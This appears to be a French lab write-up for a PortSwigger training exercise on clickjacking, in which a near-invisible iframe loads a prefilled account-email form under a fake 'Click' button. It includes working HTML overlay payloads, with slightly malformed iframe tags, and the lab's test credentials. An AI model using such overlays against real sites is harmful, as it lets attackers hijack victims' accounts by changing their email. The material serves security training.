---
icon: arrow-pointer
---

# Clickjacking — champs de formulaire préremplis via paramètre d’URL

### Clickjacking with form input data prefilled from a URL parameter

{% embed url="https://portswigger.net/web-security/clickjacking/lab-prefilled-form-input" %}

Changer l’adresse e-mail d’un utilisateur en profitant d’un formulaire sur la page de compte qui accepte un paramètre `email` dans l’URL. L’attaque consiste à afficher la page ciblée dans un `iframe` (rendu quasiment invisible) et à inciter la victime à cliquer sur un élément factice “Click me” qui superpose le bouton **Mettre à jour l’e-mail** du site vulnérable. Le lab est résolu lorsque l’email du compte a été modifié.

#### Identifiants fournis

* Utilisateur : `wiener`
* Mot de passe : `peter`
* La page de gestion du compte utilise un token CSRF, mais ce token est traité côté même page — il n’empêche pas une mise à jour si le formulaire est soumis depuis l’intérieur du `iframe` chargé depuis le domaine cible.

<figure><img src="../../.gitbook/assets/image (363).png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/image (364).png" alt=""><figcaption></figcaption></figure>

* Il est possible de préremplir le champ e-mail en passant `?email=<valeur>` dans l’URL de la page `/my-account`. Exemple : `?email=jordan@test.com`.

<figure><img src="../../.gitbook/assets/image (365).png" alt=""><figcaption></figcaption></figure>

```javascript
<style>
iframe{
width: 500px;
height: 600px;
}
</style>
<iframe src="https://0aea005903313cc281be1bec00ad002d.web-security-academy.net/my-account?email=hacked@jordan.com" </iframe>
```

<figure><img src="../../.gitbook/assets/image (366).png" alt=""><figcaption></figcaption></figure>

1. Charger la page de compte vulnérable dans un `iframe` en ajoutant le paramètre `email` avec l’adresse que l’on souhaite imposer.
2. Rendre l’`iframe` quasi-invisible (faible opacité ou positionnement) de manière à superposer un élément déclencheur visible sur la page d’attaque.
3. Placer un faux bouton / label « Click » que la victime cliquera, et qui correspond spatialement au bouton réel « Mettre à jour l’e-mail » dans l’`iframe`.
4. Lorsque la victime clique, le clic est en réalité transmis au bouton du formulaire dans l’`iframe` et soumet le formulaire avec l’e-mail prérempli.

```html
<style>
iframe{
width: 500px;
height: 600px;
opacity: 0.01;
}
div{
position: relative;
top: 455px;
left: 80px;
}
</style>
<div>Click</div>
<iframe src="https://0aea005903313cc281be1bec00ad002d.web-security-academy.net/my-account?email=hacked@jordan.com" </iframe>
```

<figure><img src="../../.gitbook/assets/image (367).png" alt=""><figcaption></figcaption></figure>
